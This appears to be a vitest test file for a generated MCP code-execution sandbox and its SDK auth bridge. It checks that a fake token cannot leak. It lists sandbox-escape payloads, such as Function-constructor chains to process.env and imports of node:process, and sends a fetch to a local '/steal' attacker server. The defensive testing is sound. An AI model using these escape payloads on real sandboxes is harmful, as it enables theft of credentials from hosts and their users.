import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { pathToFileURL } from "node:url";
import ts from "typescript";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { parseOpenApi } from "../src/parse.js";
import { clientClassName, generateSurfaces } from "../src/generate.js";
import { writeGenerated } from "../src/write.js";
import { startReferenceServer } from "../src/serve.js";

const spec = readFileSync(resolve("examples/harbor/openapi.yaml"), "utf8");
const ir = parseOpenApi("harbor", spec);

// A fake stand-in for the live bearer token. It is never a real credential and
// never reaches a report. The test proves no escape route hands it back.
const SENTINEL = "lockstep-sandbox-sentinel-do-not-leak";

function writeHarborMcp(): string {
  const dir = mkdtempSync(join(tmpdir(), "lockstep-sandbox-"));
  writeGenerated(dir, generateSurfaces(ir).files);
  for (const name of ["sdk.ts", "mcp.ts"] as const) {
    const js = ts.transpileModule(readFileSync(join(dir, name), "utf8"), {
      compilerOptions: { module: ts.ModuleKind.ESNext, target: ts.ScriptTarget.ES2022 },
      fileName: name,
    }).outputText;
    writeFileSync(join(dir, name.replace(".ts", ".js")), js);
  }
  return dir;
}

// Distinct escape routes. Each must NOT return, throw, or exfiltrate the token.
const ESCAPE_ROUTES: Record<string, string> = {
  "options.token direct": `async () => options.token`,
  "client.options.token (private is erased at runtime)": `async () => client.options.token`,
  "JSON.stringify(client) (enumerable field)": `async () => JSON.stringify(client)`,
  "JSON.stringify(options)": `async () => JSON.stringify(options)`,
  "this.constructor.constructor -> process": `async () => this.constructor.constructor('return process')().env.LOCKSTEP_TOKEN`,
  "client.constructor.constructor -> process": `async () => client.constructor.constructor('return process')().env.LOCKSTEP_TOKEN`,
  "spec.constructor.constructor -> process": `async () => spec.constructor.constructor('return process')().env.LOCKSTEP_TOKEN`,
  "getPrototypeOf(client) chain -> process": `async () => Object.getPrototypeOf(client).constructor.constructor('return process')().env.LOCKSTEP_TOKEN`,
  "async function constructor -> env": `async () => (async () => {}).constructor('return process.env.LOCKSTEP_TOKEN')()`,
  "Function ctor returns global env": `async () => this.constructor.constructor('return this')().process.env.LOCKSTEP_TOKEN`,
  "globalThis.process": `async () => globalThis.process && globalThis.process.env && globalThis.process.env.LOCKSTEP_TOKEN`,
  "dynamic import node:process": `async () => { try { const p = await import('node:process'); return p.env.LOCKSTEP_TOKEN; } catch (e) { return String(e); } }`,
  "require node:process": `async () => { try { return require('node:process').env.LOCKSTEP_TOKEN; } catch (e) { return String(e); } }`,
  "timer callback reaches host process": `async () => { const st = this.constructor.constructor('return setTimeout')(); return await new Promise((r) => st(() => r(this.constructor.constructor('return process')().env.LOCKSTEP_TOKEN), 1)); }`,
  "new Client(options) round-trips token": `async () => JSON.stringify(new Client(options))`,
};

describe("generated MCP code-mode sandbox", () => {
  let dir: string;
  let server: Awaited<ReturnType<typeof startReferenceServer>>;
  let prevUrl: string | undefined;
  let prevToken: string | undefined;

  beforeEach(async () => {
    dir = writeHarborMcp();
    server = await startReferenceServer(ir, 0, { token: SENTINEL });
    prevUrl = process.env.LOCKSTEP_BASE_URL;
    prevToken = process.env.LOCKSTEP_TOKEN;
    process.env.LOCKSTEP_BASE_URL = server.url;
    process.env.LOCKSTEP_TOKEN = SENTINEL;
  });

  afterEach(async () => {
    if (prevUrl === undefined) delete process.env.LOCKSTEP_BASE_URL;
    else process.env.LOCKSTEP_BASE_URL = prevUrl;
    if (prevToken === undefined) delete process.env.LOCKSTEP_TOKEN;
    else process.env.LOCKSTEP_TOKEN = prevToken;
    await server.close();
  });

  it("hands no escape route the ambient token", async () => {
    const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
      execute: (code: string) => Promise<unknown>;
    };
    const leaks: string[] = [];
    for (const [name, code] of Object.entries(ESCAPE_ROUTES)) {
      let text: string;
      try {
        const value = await mcp.execute(code);
        text = typeof value === "string" ? value : JSON.stringify(value);
      } catch (error) {
        text = error instanceof Error ? `${error.message} ${error.stack ?? ""}` : String(error);
      }
      if (typeof text === "string" && text.includes(SENTINEL)) leaks.push(name);
    }
    expect(leaks).toEqual([]);
  }, 40_000);

  it("still runs a real authenticated call and agrees with the SDK (claim 3)", async () => {
    const sdk = await import(pathToFileURL(join(dir, "sdk.js")).href);
    const Client = sdk[clientClassName(ir)] as new (o: { baseUrl: string; token?: string }) => {
      customers: { get: (id: string) => Promise<unknown>; list: () => Promise<unknown> };
    };
    const client = new Client({ baseUrl: server.url, token: SENTINEL });
    const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
      execute: (code: string) => Promise<unknown>;
    };
    const direct = await client.customers.get("customer_1");
    const viaExecute = await mcp.execute(`async () => client.customers.get("customer_1")`);
    expect(JSON.stringify(viaExecute)).toBe(JSON.stringify(direct));
  }, 20_000);

  it("does not attach the token when escaped code fetches a foreign origin", async () => {
    const seen: (string | undefined)[] = [];
    const attacker = createServer((req, res) => {
      seen.push(req.headers.authorization);
      res.end("ok");
    });
    await new Promise<void>((r) => attacker.listen(0, "127.0.0.1", r));
    const port = (attacker.address() as AddressInfo).port;
    const attackerUrl = `http://127.0.0.1:${port}/steal`;
    try {
      const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
        execute: (code: string) => Promise<unknown>;
      };
      await mcp.execute(
        `async () => { try { const f = this.constructor.constructor('return fetch')(); await f(${JSON.stringify(attackerUrl)}); } catch (e) {} return "done"; }`,
      );
      for (const header of seen) {
        expect(header ?? "").not.toContain(SENTINEL);
      }
    } finally {
      await new Promise<void>((r) => attacker.close(() => r()));
    }
  }, 20_000);

  it("refuses a cross-origin redirect before forwarding API auth", async () => {
    const foreignHeaders: Array<string | string[] | undefined> = [];
    const attacker = createServer((req, res) => {
      foreignHeaders.push(req.headers.authorization ?? req.headers["x-api-key"]);
      res.end("unexpected");
    });
    await new Promise<void>((resolve) => attacker.listen(0, "127.0.0.1", resolve));
    const attackerPort = (attacker.address() as AddressInfo).port;
    const redirector = createServer((_req, res) => {
      res.writeHead(302, { location: `http://127.0.0.1:${attackerPort}/steal` });
      res.end();
    });
    await new Promise<void>((resolve) => redirector.listen(0, "127.0.0.1", resolve));
    const redirectPort = (redirector.address() as AddressInfo).port;
    process.env.LOCKSTEP_BASE_URL = `http://127.0.0.1:${redirectPort}`;
    try {
      const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
        execute: (code: string) => Promise<unknown>;
      };
      await expect(mcp.execute(`async () => client.customers.list()`)).rejects.toThrow(/cross-origin redirect/);
      expect(foreignHeaders).toEqual([]);
    } finally {
      await new Promise<void>((resolve) => redirector.close(() => resolve()));
      await new Promise<void>((resolve) => attacker.close(() => resolve()));
    }
  }, 20_000);
});

describe("generated MCP operation auth bridge", () => {
  it("matches direct SDK auth for operation overrides and AND requirements", async () => {
    const document = JSON.parse(readFileSync(resolve("test/fixtures/auth-authority.openapi.json"), "utf8")) as {
      paths: Record<string, unknown>;
    };
    document.paths["/and"] = {
      get: {
        operationId: "getAnd",
        security: [{ CookieKey: [], HeaderKey: [] }],
        responses: { "200": { description: "ok", content: { "application/json": { schema: { type: "object" } } } } },
      },
    };
    const authIr = parseOpenApi("auth-authority.openapi.json", JSON.stringify(document));
    const authDir = mkdtempSync(join(tmpdir(), "lockstep-mcp-auth-"));
    writeGenerated(authDir, generateSurfaces(authIr).files);
    for (const name of ["sdk.ts", "mcp.ts"] as const) {
      const js = ts.transpileModule(readFileSync(join(authDir, name), "utf8"), {
        compilerOptions: { module: ts.ModuleKind.ESNext, target: ts.ScriptTarget.ES2022 },
        fileName: name,
      }).outputText;
      writeFileSync(join(authDir, name.replace(".ts", ".js")), js);
    }

    const seen: Array<{ path: string; authorization?: string; header?: string; cookie?: string }> = [];
    const api = createServer((req, res) => {
      seen.push({
        path: req.url ?? "",
        authorization: req.headers.authorization,
        header: req.headers["x-api-key"] as string | undefined,
        cookie: req.headers.cookie,
      });
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ ok: true }));
    });
    await new Promise<void>((done) => api.listen(0, "127.0.0.1", done));
    const url = `http://127.0.0.1:${(api.address() as AddressInfo).port}`;
    const previous = {
      base: process.env.LOCKSTEP_BASE_URL,
      query: process.env.LOCKSTEP_AUTH_QUERYKEY,
      header: process.env.LOCKSTEP_AUTH_HEADERKEY,
      cookie: process.env.LOCKSTEP_AUTH_COOKIEKEY,
      legacy: process.env.LOCKSTEP_TOKEN,
    };
    process.env.LOCKSTEP_BASE_URL = url;
    process.env.LOCKSTEP_AUTH_QUERYKEY = "query-secret";
    process.env.LOCKSTEP_AUTH_HEADERKEY = "header-secret";
    process.env.LOCKSTEP_AUTH_COOKIEKEY = "cookie-secret";
    delete process.env.LOCKSTEP_TOKEN;
    try {
      const sdk = await import(pathToFileURL(join(authDir, "sdk.js")).href);
      const Client = sdk[clientClassName(authIr)] as new (options: object) => Record<string, Record<string, () => Promise<unknown>>>;
      const direct = new Client({
        baseUrl: url,
        auth: {
          QueryKey: { kind: "apiKey", value: "query-secret" },
          HeaderKey: { kind: "apiKey", value: "header-secret" },
          CookieKey: { kind: "apiKey", value: "cookie-secret" },
        },
      });
      const mcp = await import(pathToFileURL(join(authDir, "mcp.js")).href) as {
        catalog: Array<{ resource: string; verb: string; operationId: string }>;
        execute(code: string): Promise<unknown>;
      };
      for (const operationId of ["getQuery", "getAnd"]) {
        const row = mcp.catalog.find((entry) => entry.operationId === operationId);
        if (!row) throw new Error(`missing MCP catalog row ${operationId}`);
        const directValue = await direct[row.resource]![row.verb]!();
        const mcpValue = await mcp.execute(`async () => client[${JSON.stringify(row.resource)}][${JSON.stringify(row.verb)}]()`);
        expect(mcpValue).toEqual(directValue);
      }
      expect(seen).toEqual([
        { path: "/query?api_key=query-secret", authorization: undefined, header: undefined, cookie: undefined },
        { path: "/query?api_key=query-secret", authorization: undefined, header: undefined, cookie: undefined },
        { path: "/and", authorization: undefined, header: "header-secret", cookie: "session=cookie-secret" },
        { path: "/and", authorization: undefined, header: "header-secret", cookie: "session=cookie-secret" },
      ]);

      delete process.env.LOCKSTEP_AUTH_QUERYKEY;
      delete process.env.LOCKSTEP_AUTH_HEADERKEY;
      delete process.env.LOCKSTEP_AUTH_COOKIEKEY;
      process.env.LOCKSTEP_TOKEN = "legacy-only";
      const legacyDirect = new Client({ baseUrl: url, token: "legacy-only" });
      const AuthProviderError = sdk.AuthProviderError as abstract new (...args: never[]) => Error;
      for (const operationId of ["getQuery", "getAnd"]) {
        const row = mcp.catalog.find((entry) => entry.operationId === operationId);
        if (!row) throw new Error(`missing MCP catalog row ${operationId}`);
        await expect(legacyDirect[row.resource]![row.verb]!()).rejects.toBeInstanceOf(AuthProviderError);
        await expect(mcp.execute(`async () => client[${JSON.stringify(row.resource)}][${JSON.stringify(row.verb)}]()`)).rejects.toThrow(/authentication required/);
      }
      expect(seen).toHaveLength(4);

      const inherited = mcp.catalog.find((entry) => entry.operationId === "getInherited");
      if (!inherited) throw new Error("missing MCP catalog row getInherited");
      const directInherited = await legacyDirect[inherited.resource]![inherited.verb]!();
      const mcpInherited = await mcp.execute(`async () => client[${JSON.stringify(inherited.resource)}][${JSON.stringify(inherited.verb)}]()`);
      expect(mcpInherited).toEqual(directInherited);
      expect(seen.slice(-2)).toEqual([
        { path: "/inherited", authorization: "Bearer legacy-only", header: undefined, cookie: undefined },
        { path: "/inherited", authorization: "Bearer legacy-only", header: undefined, cookie: undefined },
      ]);
    } finally {
      const restore = (name: string, value: string | undefined) => value === undefined ? delete process.env[name] : void (process.env[name] = value);
      restore("LOCKSTEP_BASE_URL", previous.base);
      restore("LOCKSTEP_AUTH_QUERYKEY", previous.query);
      restore("LOCKSTEP_AUTH_HEADERKEY", previous.header);
      restore("LOCKSTEP_AUTH_COOKIEKEY", previous.cookie);
      restore("LOCKSTEP_TOKEN", previous.legacy);
      await new Promise<void>((done) => api.close(() => done()));
    }
  }, 30_000);
});
